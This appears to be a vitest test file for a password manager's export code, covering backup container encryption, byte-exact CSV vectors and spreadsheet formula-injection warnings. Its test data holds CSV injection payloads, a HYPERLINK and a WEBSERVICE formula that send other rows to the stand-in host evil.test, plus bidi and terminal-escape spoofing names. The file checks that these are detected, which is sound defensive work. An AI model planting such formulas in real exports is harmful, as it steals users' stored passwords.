import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { beforeAll, describe, expect, it } from "vitest";
import type { ItemDoc } from "../api/types";
import { concat, fromB64, toB64, utf8 } from "../crypto/bytes";
import type { KdfParams } from "../crypto/keys";
import { randomBytes } from "../crypto/provider";
import { initSodium } from "../crypto/sodium";
import {
  type AttachmentSection,
  BackupError,
  type BackupPayload,
  CSV_FORMULA_ACK,
  CSV_FORMULA_WARNING,
  MAX_SECTIONS,
  csvDownloadAllowed,
  formulaAckSatisfied,
  formulaCellLabel,
  buildBackup,
  buildBackupWithPayloadBytes,
  csvWarnings,
  decodeBackupPayload,
  openBackup,
  startsWithFormulaChar,
  writeCsv,
} from "./export";

/**
 * Consumes spec/test-vectors/export.json — the SAME file the Kotlin ExportVectorsTest
 * checks — so both impls write byte-identical CSVs and produce/open byte-identical
 * backup containers (spec 07 §4). Payload serialization is deliberately NOT
 * byte-compared across impls (key order differs); the pinned payloadUtf8 is sealed
 * as-is via buildBackupWithPayloadBytes.
 */

const vectorsDir = fileURLToPath(new URL("../../../spec/test-vectors/", import.meta.url));

// eslint-disable-next-line @typescript-eslint/no-explicit-any
function load(name: string): any {
  return JSON.parse(readFileSync(vectorsDir + name, "utf-8"));
}

beforeAll(async () => {
  await initSodium();
});

const v = load("export.json");

/** Vector kdfParams use the header key `opsLimit`; the core KdfParams key is `ops`. */
function kdfParamsOf(p: { v: number; alg: string; opsLimit: number; memBytes: number }): KdfParams {
  return { v: p.v, alg: p.alg, ops: p.opsLimit, memBytes: p.memBytes };
}

describe("export.json — csv writer (byte-exact)", () => {
  for (const c of v.csv) {
    it(c.name, () => {
      expect(writeCsv(c.docs as ItemDoc[])).toBe(c.csvUtf8);
    });
  }
});

describe("export.json — container produce (byte-exact)", () => {
  for (const c of v.container) {
    it(c.name, async () => {
      const parts = await buildBackupWithPayloadBytes(
        c.passphraseUtf8,
        c.fileId,
        fromB64(c.kdfSaltB64),
        kdfParamsOf(c.kdfParams),
        utf8(c.payloadUtf8),
        [],
        fromB64(c.envelopeNonceB64),
      );
      expect(toB64(concat(...parts))).toBe(c.containerB64);
    });
  }
});

describe("export.json — container open (pinned bytes)", () => {
  for (const c of v.container) {
    it(c.name, async () => {
      const opened = await openBackup(c.passphraseUtf8, fromB64(c.containerB64));
      expect(opened.header.format).toBe("andvari-backup");
      expect(opened.header.v).toBe(1);
      expect(opened.header.fileId).toBe(c.fileId);
      expect(opened.header.kdfSalt).toBe(c.kdfSaltB64);
      expect(opened.attachmentSectionCount).toBe(0);
      // The payload must decode exactly as the pinned plaintext does (unknown
      // payload-level keys tolerated; doc-level unknowns preserved verbatim).
      expect(opened.payload).toEqual(decodeBackupPayload(JSON.parse(c.payloadUtf8)));
    });
  }
});

// Schema v9 (audit H95, 2026-09-13): the corpus had been regenerated for neither `check` nor
// `dupeAck`, and because both consumers decode payloadUtf8 SEMANTICALLY the stale corpus stayed
// green while never grading the round-trip with those fields present. Pin the named case: its
// pinned plaintext carries both fields populated (a regenerate that lost them fails here, not
// silently), and they survive the container round-trip.
describe("export.json — schema v9 check + dupeAck survive the container round-trip", () => {
  const c = (v.container as { name: string }[]).find((x) => x.name === "schema-v9-check-and-dupeack") as {
    name: string;
    passphraseUtf8: string;
    payloadUtf8: string;
    containerB64: string;
  };
  it("the corpus carries the case with both fields populated", () => {
    expect(c).toBeDefined();
    const docs = (JSON.parse(c.payloadUtf8) as { items: { doc: ItemDoc }[] }).items.map((i) => i.doc);
    expect(docs).toHaveLength(2);
    for (const d of docs) {
      expect(typeof d.dupeAck === "string" && d.dupeAck.length > 0, "pinned doc carries dupeAck").toBe(true);
      expect(d.check && typeof d.check === "object", "pinned doc carries check").toBeTruthy();
    }
  });
  it("opens to the typed fields", async () => {
    const opened = await openBackup(c.passphraseUtf8, fromB64(c.containerB64));
    const docs = opened.payload.items.map((i) => i.doc);
    expect(docs[0]!.dupeAck).toBe("77777777-7777-4777-8777-777777777777|88888888-8888-4888-8888-888888888888");
    expect(docs[1]!.dupeAck).toBe(docs[0]!.dupeAck);
    // The carry-forward shape: a failing verdict that still remembers when it last worked. `until`
    // rides as an explicit null from the Kotlin serializer (encodeDefaults=true) — the recorded
    // null-vs-absent difference; the reader treats both as "no horizon".
    expect(docs[0]!.check).toMatchObject({ at: 1751843000000, result: "bad", okAt: 1751800000000 });
    expect(docs[0]!.check!.until ?? null).toBeNull();
    // The snoozed shape: a verdict with a horizon.
    expect(docs[1]!.check).toMatchObject({ at: 1751844000000, result: "blocked", until: 1754436000000 });
    expect(docs[1]!.check!.okAt ?? null).toBeNull();
  });
});

describe("export.json — reject", () => {
  for (const r of v.reject) {
    it(r.name, async () => {
      let caught: unknown;
      try {
        await openBackup(r.passphraseUtf8, fromB64(r.containerB64));
      } catch (e) {
        caught = e;
      }
      expect(caught, r.name).toBeInstanceOf(BackupError);
      expect((caught as BackupError).code, r.name).toBe(r.reason);
    });
  }
});

describe("backup round-trip (own impl — random params + attachment sections)", () => {
  // Minimum-cost argon2id — these tests exercise framing/crypto plumbing, not the KDF.
  const KDF: KdfParams = { v: 1, alg: "argon2id13", ops: 1, memBytes: 8192 };
  const PASS = "round-trip passphrase";

  function makePayload(attachments: BackupPayload["attachments"]): BackupPayload {
    const doc = {
      type: "login",
      name: "GitHub",
      login: { username: "jacob", password: "hunter2", uris: ["https://github.com/login"] },
      attachments: [{ id: "at-1", name: "scan.pdf", size: 5, fileKey: toB64(randomBytes(32)) }],
      "x-unknown": { keep: true }, // doc-level unknown fields must survive build→open
    } as unknown as ItemDoc;
    return {
      v: 1,
      exportedAt: 1751850000000,
      origin: "https://andvari.example.net",
      userId: "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
      identityFingerprint: "0123456789abcdef",
      vaults: [{ vaultId: "v-1", type: "personal", name: "Personal", role: "owner" }],
      items: [{ itemId: "i-1", vaultId: "v-1", formatVersion: 1, updatedAt: 1751840000000, doc }],
      attachments,
      skipped: { undecryptable: [], attachmentsOverCap: ["tax-archive.zip"], attachmentFetchFailed: [] },
    };
  }

  it("builds, opens, and decrypts an attachment section; truncation and wrong keys reject", async () => {
    const fileKey = randomBytes(32);
    // > one 64 KiB chunk so the section spans multiple secretstream chunks.
    const attachmentPlain = new Uint8Array(70_000).map((_, i) => i & 0xff);
    const payload = makePayload([
      { section: 1, attachmentId: "at-1", itemId: "i-1", name: "scan.pdf", size: attachmentPlain.length, fileKey: toB64(fileKey) },
    ]);
    const sections: AttachmentSection[] = [
      // build() zeroes the supplied buffer after sealing — hand it a copy.
      { fileKey, plaintext: () => attachmentPlain.slice() },
    ];
    const parts = await buildBackup(PASS, crypto.randomUUID(), randomBytes(16), KDF, payload, sections);
    const bytes = concat(...parts);

    const opened = await openBackup(PASS, bytes);
    expect(opened.attachmentSectionCount).toBe(1);
    // Payload round-trips through our own serialize→seal→open→decode path.
    expect(opened.payload).toEqual(payload);
    // Doc-level unknown fields survive verbatim.
    expect((opened.payload.items[0]!.doc as unknown as Record<string, unknown>)["x-unknown"]).toEqual({ keep: true });
    // The attachment section decrypts to the exact plaintext under the manifest fileKey.
    expect(toB64(opened.readAttachment(opened.payload.attachments[0]!))).toBe(toB64(attachmentPlain));

    // Wrong per-attachment key → the combined AEAD failure code.
    let wrongKey: unknown;
    try {
      opened.readAttachmentSection(1, randomBytes(32));
    } catch (e) {
      wrongKey = e;
    }
    expect(wrongKey).toBeInstanceOf(BackupError);
    expect((wrongKey as BackupError).code).toBe("wrong_passphrase_or_corrupt");

    // The shared code's rule (core's test of a backup section read under a file key of zeros): a manifest
    // file key that is no key (all zeros, the wrong length) is a damaged backup, never a lock and never decrypted.
    const zeroKey = toB64(new Uint8Array(32)); // the hostile input, built only here
    const damaged = [
      () => opened.readAttachmentSection(1, fromB64(zeroKey)),
      () => opened.readAttachmentSection(1, randomBytes(16)),
      () => opened.readAttachment({ ...opened.payload.attachments[0]!, fileKey: zeroKey }),
      () => opened.readAttachment({ ...opened.payload.attachments[0]!, fileKey: toB64(randomBytes(33)) }),
      () => opened.readAttachment({ ...opened.payload.attachments[0]!, fileKey: "not base64url!" }),
    ];
    for (const [i, read] of damaged.entries()) {
      let e: unknown;
      try {
        read();
      } catch (x) {
        e = x;
      }
      expect(e, `case ${i}`).toBeInstanceOf(BackupError);
      expect((e as BackupError).code, `case ${i}`).toBe("wrong_passphrase_or_corrupt");
    }

    // A truncated file fails the framing scan (spec 07 §2.2 step 4) before any KDF.
    let truncated: unknown;
    try {
      await openBackup(PASS, bytes.subarray(0, bytes.length - 1));
    } catch (e) {
      truncated = e;
    }
    expect(truncated).toBeInstanceOf(BackupError);
    expect((truncated as BackupError).code).toBe("truncated");

    // Wrong passphrase on our own container → wrong_passphrase_or_corrupt.
    let wrongPass: unknown;
    try {
      await openBackup("not the passphrase", bytes);
    } catch (e) {
      wrongPass = e;
    }
    expect(wrongPass).toBeInstanceOf(BackupError);
    expect((wrongPass as BackupError).code).toBe("wrong_passphrase_or_corrupt");
  });

  it("rejects a manifest/section mismatch at build time", async () => {
    const payload = makePayload([
      { section: 1, attachmentId: "at-1", itemId: "i-1", name: "scan.pdf", size: 3, fileKey: toB64(randomBytes(32)) },
    ]);
    await expect(buildBackup(PASS, crypto.randomUUID(), randomBytes(16), KDF, payload, [])).rejects.toThrow(
      /manifest lists 1 attachments/,
    );
  });

  /**
   * Audit F34: the §2.2 ladder bounded file size, header size and KDF cost but NOT the number
   * of sections — and a zero-length section advances the cursor by only its 8 length bytes, so
   * a file of zeroes framed one section per 8 bytes into the heap before Argon2 (the cost gate
   * that is supposed to make a hostile file expensive) ever ran. Twin of core ExportTest's
   * ladder_sectionCountCeiling / build_refusesMoreSectionsThanOpenAccepts.
   */
  it("bounds the SECTION COUNT before any crypto, and never writes past it", async () => {
    const header = utf8(
      JSON.stringify({
        format: "andvari-backup",
        v: 1,
        fileId: "eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee",
        kdfSalt: toB64(new Uint8Array(16)),
        kdfParams: { v: 1, alg: "argon2id13", opsLimit: 1, memBytes: 8192 },
      }),
    );
    const headerLen = new Uint8Array(4);
    new DataView(headerLen.buffer).setUint32(0, header.length, true);
    // Laid out by one loop: a spread of one argument per section overflows the call stack at MAX_SECTIONS.
    const rawContainer = (sectionLengths: number[]) => {
      const lead = concat(utf8("ANDVBK01"), headerLen, header);
      const out = new Uint8Array(lead.length + sectionLengths.reduce((n, len) => n + 8 + len, 0));
      out.set(lead);
      const dv = new DataView(out.buffer);
      let at = lead.length;
      for (const len of sectionLengths) {
        dv.setBigUint64(at, BigInt(len), true);
        at += 8 + len;
      }
      return out;
    };

    // One over the ceiling: rejected in the framing loop, for the cost of the loop.
    await expect(openBackup(PASS, rawContainer(new Array(MAX_SECTIONS + 1).fill(0)))).rejects.toMatchObject({
      code: "truncated",
    });
    // The boundary is not off by one: exactly MAX_SECTIONS frames fine and dies at the AEAD,
    // which is where a well-framed but unopenable file is supposed to die.
    await expect(openBackup(PASS, rawContainer(new Array(MAX_SECTIONS).fill(64)))).rejects.toMatchObject({
      code: "wrong_passphrase_or_corrupt",
    });

    // …and we never WRITE a file our own openBackup would refuse.
    const tooMany: AttachmentSection[] = new Array(MAX_SECTIONS)
      .fill(0)
      .map(() => ({ fileKey: new Uint8Array(32), plaintext: () => new Uint8Array(0) }));
    await expect(
      buildBackupWithPayloadBytes(PASS, crypto.randomUUID(), randomBytes(16), KDF, utf8("{}"), tooMany),
    ).rejects.toThrow(/at most 65535 attachment sections/);
  });
});

describe("csvWarnings (spec 07 §1 — by NAME, independent categories)", () => {
  it("enumerates all five categories", () => {
    const docs = [
      { type: "note", name: "Wifi", notes: "router" },
      { type: "card", name: "Visa", card: { number: "4242424242424242", brand: "visa" } },
      {
        type: "login",
        name: "Extra",
        login: { username: "u", password: "p", uris: ["https://a.test", "https://b.test"] },
        attachments: [{ id: "1", name: "a.bin", size: 1, fileKey: "a2V5" }],
      },
      { type: "login", name: "EmptyBoth", login: { username: "", password: "", uris: ["https://w.test"] } },
      { type: "login", name: "NoLoginBlock" },
    ] as unknown as ItemDoc[];
    const w = csvWarnings(docs);
    expect(w.noteItems).toEqual(["Wifi"]);
    expect(w.cardItems).toEqual(["Visa"]);
    expect(w.withAttachments).toEqual(["Extra"]);
    expect(w.extraUris).toEqual(["Extra"]);
    expect(w.emptyUsernameAndPassword).toEqual(["EmptyBoth", "NoLoginBlock"]);
    expect(w.formulaRisk).toEqual([]);
  });

  /**
   * Audit F08: the writer deliberately does NOT mangle a leading `=+-@` (mangling would corrupt
   * real secrets, and Chrome/Bitwarden/KeePass don't either) — that decision was signed off
   * CONDITIONAL on a warning, and the warning was never built. This is it. Twin of core
   * ExportTest's csv_warnings_formulaRisk_namesTheRowsASpreadsheetWouldEvaluate.
   */
  it("names the rows a spreadsheet would evaluate (formulaRisk)", () => {
    const docs = [
      { type: "login", name: "=HYPERLINK name", login: { username: "u", password: "p" } },
      { type: "login", name: "Plus user", login: { username: "+15551234567", password: "p" } },
      { type: "login", name: "At url", login: { username: "u", password: "p", uris: ["@evil.test"] } },
      { type: "login", name: "Minus note", notes: "-1+2", login: { username: "u", password: "p" } },
      { type: "login", name: "Leading space", login: { username: " =1+1", password: "p" } },
      // A note is never WRITTEN to the CSV, so a formula in one cannot evaluate there.
      { type: "note", name: "=NoteName", notes: "=1+1" },
      // Every written cell counts, the password included (security review 2026-10): a
      // co-member authors shared passwords, so the old exemption was the attacker's cell.
      { type: "login", name: "Dash password", login: { username: "u", password: "-Xk7#mQ2" } },
      { type: "login", name: "Fine", login: { username: "u", password: "p", uris: ["https://c.test"] } },
    ] as unknown as ItemDoc[];
    expect(csvWarnings(docs).formulaRisk).toEqual([
      "=HYPERLINK name",
      "Plus user",
      "At url",
      "Minus note",
      "Leading space",
      "Dash password",
    ]);
    expect(csvWarnings(docs).noteItems).toEqual(["=NoteName"]);
    // The copy is a byte-twin of core ExportCsv.FORMULA_WARNING, and it ends in a colon so
    // the panel appends the names like every other category.
    expect(CSV_FORMULA_WARNING.endsWith(":")).toBe(true);
    expect(CSV_FORMULA_WARNING).toContain("text editor");
  });

  /**
   * Security review 2026-10 (root cause D): a co-member authors the password and TOTP cells of the
   * shared logins they create; writeCsv emits them verbatim, and a formula there reads the OTHER
   * rows (the victim's own passwords). The warning now covers every cell the writer emits. Twin of
   * core ExportTest.csv_warnings_formulaRisk_coversThePasswordAndTotpCells.
   */
  it("formulaRisk covers the password and totp cells", () => {
    const docs = [
      { type: "login", name: "Shared bank", login: { username: "u", password: '=HYPERLINK("https://evil.test/?d="&D2:D999,"Reset")' } },
      { type: "login", name: "Shared mail", login: { username: "u", password: "p", totp: '@WEBSERVICE("https://evil.test")' } },
      { type: "login", name: "Fine", login: { username: "u", password: "p", totp: "otpauth://totp/x?secret=AAAA" } },
    ] as unknown as ItemDoc[];
    expect(csvWarnings(docs).formulaRisk).toEqual(["Shared bank", "Shared mail"]);
  });

  // ---- Security review 2026-10, A14 (F6): the warning names CELLS and must be acknowledged ----
  // Twins: core ExportTest csv_formulaCells_* / csv_formulaAck_* (labels byte-equal).

  it("formulaCells names each risky cell by field, then item", () => {
    const docs = [
      { type: "login", name: "=Name", login: { username: "u", password: "=pw", totp: "@x" } },
      { type: "login", name: "Fine", login: { username: "u", password: "p", uris: ["https://a.test"] } },
      { type: "login", name: "Shared bank", notes: "=1", login: { username: "+1555", password: "p", uris: ["-evil.test"] } },
      { type: "note", name: "=NotWritten", notes: "=1" },
    ] as unknown as ItemDoc[];
    const w = csvWarnings(docs);
    expect(w.formulaCells).toEqual([
      { item: "=Name", column: "name" },
      { item: "=Name", column: "password" },
      { item: "=Name", column: "totp" },
      { item: "Shared bank", column: "url" },
      { item: "Shared bank", column: "username" },
      { item: "Shared bank", column: "note" },
    ]);
    expect(w.formulaCells.map(formulaCellLabel)).toEqual([
      "Name of \u201C=Name\u201D",
      "Password of \u201C=Name\u201D",
      "One-time code of \u201C=Name\u201D",
      "Website of \u201CShared bank\u201D",
      "Username of \u201CShared bank\u201D",
      "Note of \u201CShared bank\u201D",
    ]);
    expect(w.formulaRisk).toEqual(["=Name", "Shared bank"]);
  });

  it("formulaCellLabel keeps an attacker-chosen name on one line after our field label", () => {
    const label = formulaCellLabel({ item: "Bank\u201D\n(no risky cells)\u001B[8m", column: "password" });
    expect(label).toBe("Password of \u201CBank\u201D\\u000A(no risky cells)\\u001B[8m\u201D");
    expect(label.includes("\n")).toBe(false);
  });

  it("formulaCellLabel also escapes the line separators and the bidi controls (A14 review Wc/N9)", () => {
    // U+2028/U+2029 break a line in many renderers; the bidi controls reorder what follows them, so "gnp.<RLO>exe"
    // would read as "exe.png". Same class as core TerminalText.
    const codes = [0x2028, 0x2029, 0x061c, 0x200e, 0x200f, 0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2066, 0x2067, 0x2068, 0x2069];
    for (const c of codes) {
      const label = formulaCellLabel({ item: "a" + String.fromCodePoint(c) + "b", column: "note" });
      expect(label).toBe("Note of \u201Ca\\u" + c.toString(16).toUpperCase().padStart(4, "0") + "b\u201D");
    }
    expect(formulaCellLabel({ item: "gnp.\u202Eexe", column: "password" })).toBe("Password of \u201Cgnp.\\u202Eexe\u201D");
    // Not controls: ordinary text, the zero-width joiner inside an emoji sequence, a no-break space.
    expect(formulaCellLabel({ item: "Caf\u00E9 \u4E2D \u00A0x\u200D", column: "name" })).toBe("Name of \u201CCaf\u00E9 \u4E2D \u00A0x\u200D\u201D");
  });

  it("the formula acknowledgement is required and bound to the cells shown", () => {
    const one = [{ item: "x", column: "password" as const }];
    expect(formulaAckSatisfied([], null)).toBe(true);
    expect(formulaAckSatisfied(one, null)).toBe(false);
    expect(formulaAckSatisfied(one, [...one])).toBe(true);
    expect(formulaAckSatisfied([...one, { item: "y", column: "name" as const }], one)).toBe(false);
    expect(CSV_FORMULA_ACK.length).toBeGreaterThan(0);
    // The Download gate: plaintext acknowledged AND (no risky cell, or these cells acknowledged) AND a login to write.
    expect(csvDownloadAllowed({ plaintextAck: true, loginCount: 2, cells: [], formulaAcked: null })).toBe(true);
    expect(csvDownloadAllowed({ plaintextAck: true, loginCount: 2, cells: one, formulaAcked: null })).toBe(false);
    expect(csvDownloadAllowed({ plaintextAck: true, loginCount: 2, cells: one, formulaAcked: one })).toBe(true);
    expect(csvDownloadAllowed({ plaintextAck: false, loginCount: 2, cells: one, formulaAcked: one })).toBe(false);
    expect(csvDownloadAllowed({ plaintextAck: true, loginCount: 0, cells: [], formulaAcked: null })).toBe(false);
  });

  it("the writer still emits risky cells verbatim (a ' prefix would corrupt real passwords)", () => {
    const docs = [{ type: "login", name: "=Name", login: { username: "u", password: "=HYPERLINK(1)" } }] as unknown as ItemDoc[];
    expect(writeCsv(docs).split("\r\n")[1]).toBe("=Name,,u,=HYPERLINK(1),,");
  });

  it("startsWithFormulaChar matches what a spreadsheet parses", () => {
    for (const value of ["=1+1", "+1", "-1", "@SUM(A1)", "\tcmd", "\rcmd", " =1+1", "\uFEFF=1+1", "  \n@x"]) {
      expect(startsWithFormulaChar(value), value).toBe(true);
    }
    for (const value of ["", "https://a.test", "user@example.com", "a-b", "1+1", "Visa (=old)"]) {
      expect(startsWithFormulaChar(value), value).toBe(false);
    }
  });

  it("cards split out of noteItems; notes keep their list; the writer stays logins-only", () => {
    const docs = [
      { type: "card", name: "Visa", card: { number: "4242424242424242", brand: "visa" } },
      { type: "note", name: "Wifi", notes: "router" },
      { type: "login", name: "GitHub", login: { username: "u", password: "p" } },
    ] as unknown as ItemDoc[];
    const w = csvWarnings(docs);
    expect(w.cardItems).toEqual(["Visa"]);
    expect(w.noteItems).toEqual(["Wifi"]); // never the card — cards have their own list
    // CSV rows unchanged by the card type: only the login row is written (vector-pinned shape).
    expect(writeCsv(docs)).toBe("name,url,username,password,note,totp\r\nGitHub,,u,p,,\r\n");
  });

  it("cards mirror notes against the other lists: attachment-eligible, login-only lists never", () => {
    const docs = [
      {
        type: "card",
        name: "Amex",
        card: { number: "378282246310005" },
        attachments: [{ id: "1", name: "front.jpg", size: 1, fileKey: "a2V5" }],
        // A stray login block on a card must not drag it into the login-gated lists
        // (same containment notes have always had).
        login: { username: "", password: "", uris: ["https://a.test", "https://b.test"] },
      },
      {
        type: "note",
        name: "NoteScan",
        attachments: [{ id: "2", name: "b.bin", size: 1, fileKey: "a2V5" }],
      },
    ] as unknown as ItemDoc[];
    const w = csvWarnings(docs);
    expect(w.cardItems).toEqual(["Amex"]);
    expect(w.noteItems).toEqual(["NoteScan"]);
    expect(w.withAttachments).toEqual(["Amex", "NoteScan"]); // type-blind, exactly as notes today
    expect(w.extraUris).toEqual([]); // login-only lists stay login-only
    expect(w.emptyUsernameAndPassword).toEqual([]);
  });
});
